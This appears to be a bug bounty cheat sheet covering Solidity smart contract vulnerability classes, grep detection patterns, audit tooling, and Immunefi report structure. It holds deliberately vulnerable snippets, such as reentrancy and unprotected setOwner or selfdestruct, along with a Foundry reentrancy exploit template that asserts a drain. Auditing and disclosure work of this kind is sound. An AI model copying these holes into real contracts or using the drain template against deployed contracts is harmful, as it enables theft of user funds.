# WEB3 / SMART CONTRACT BUG CLASSES

## Top 10 (Critical/High payout density)

### 1. Reentrancy (CRITICAL)
External call before state update. Drain pattern:
```solidity
function withdraw() external {
    uint amount = balances[msg.sender];
    (bool ok,) = msg.sender.call{value: amount}("");  // ← attacker reenters here
    balances[msg.sender] = 0;                          // ← state update too late
}
```
Variants: cross-function reentrancy, read-only reentrancy (view function returns stale data), cross-contract.

### 2. Access Control Missing
- `function setOwner(address x) public { owner = x; }` (no onlyOwner)
- `selfdestruct(payable(msg.sender))` callable by anyone
- Missing `onlyRole(...)` on AccessControl-based functions
- `initialize()` callable multiple times (uninitialized proxy implementation)

### 3. Flash Loan / Oracle Manipulation
Single-tx price oracle manipulation: borrow → swap to skew price → exploit at skewed price → repay. Vulnerable: TWAP < 30 min, single-DEX oracle, on-chain spot price as oracle. Use Chainlink/Pyth.

### 4. Integer Overflow/Underflow
Solidity <0.8 without SafeMath. Watch out: explicit `unchecked {}` blocks in 0.8+.

### 5. Signature Replay
- ecrecover without nonce → reuse signature across txs
- Cross-chain replay (no chainId in domain separator)
- Cross-contract replay (no contract addr in hash)
- EIP-712 mistakes (missing typeHash fields)
- v/r/s malleability (use ECDSA library)

### 6. Front-Running / MEV
Reveal-then-commit on prediction markets. Slippage absent on swaps. Sandwich attacks. Solution: commit-reveal, private mempool (Flashbots).

### 7. Delegatecall to User-Controlled
`target.delegatecall(data)` where target/data is attacker-controlled = total contract takeover. Watch proxies, multicall implementations.

### 8. Unchecked Return Values
`token.transfer(to, amt)` ignored — non-standard ERC20s (USDT, ZRX) return false instead of revert. Use SafeERC20.

### 9. tx.origin Auth
`require(tx.origin == owner)` — attacker phishes owner to call attacker contract → tx.origin = owner = bypass.

### 10. Accounting Desync
- Rebasing tokens (aUSDT, stETH) breaking balanceOf assumptions
- Fee-on-transfer tokens (PAXG) breaking deposit accounting
- ERC4626 share inflation attack on first depositor
- Rounding errors compounding over time

## DETECTION GREP PATTERNS
```bash
grep -rn "tx\.origin" *.sol
grep -rn "block\.timestamp\|now" *.sol  # randomness/deadline
grep -rn "delegatecall\|callcode" *.sol
grep -rn "selfdestruct\|suicide" *.sol
grep -rn "\.call{value:" *.sol  # potential reentrancy
grep -rn "transfer\(\|transferFrom\(" *.sol  # check return val handled
grep -rn "ecrecover" *.sol  # check nonce + EIP-712
grep -rn "function initialize\|constructor" *.sol  # check init protected
grep -rn "ERC4626\|asset\.transfer" *.sol  # share inflation
```

## TOOLING ORDER
1. `slither <contract>` — fast SAST, ~80% coverage of common bugs
2. `slither --print human-summary` — get function categorization
3. `mythril analyze <contract>` — symbolic execution, finds reentrancy
4. Manual review of: external calls, balance updates, access control modifiers, oracle reads
5. Foundry/Hardhat fuzz tests on critical functions

## POC TEMPLATE (Foundry)
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import "forge-std/Test.sol";
import {Target} from "../src/Target.sol";

contract Exploit is Test {
    Target target;
    function setUp() public { target = new Target(); }
    function testExploit() public {
        vm.deal(address(this), 10 ether);
        target.deposit{value: 1 ether}();
        target.withdraw();  // re-enters
        assertGt(address(this).balance, 1 ether);  // proved drain
    }
    receive() external payable {
        if (address(target).balance > 0) target.withdraw();
    }
}
```

## IMMUNEFI REPORT FORMAT
- Title: `[Severity] [Vuln Class] in [Function] allows [Attack]`
- Root cause: cite exact lines
- Attack scenario: pre-state, attack tx, post-state
- $ impact: quantify drainable funds
- Foundry PoC: working exploit test that asserts drain
- Patch: minimal diff that fixes root cause
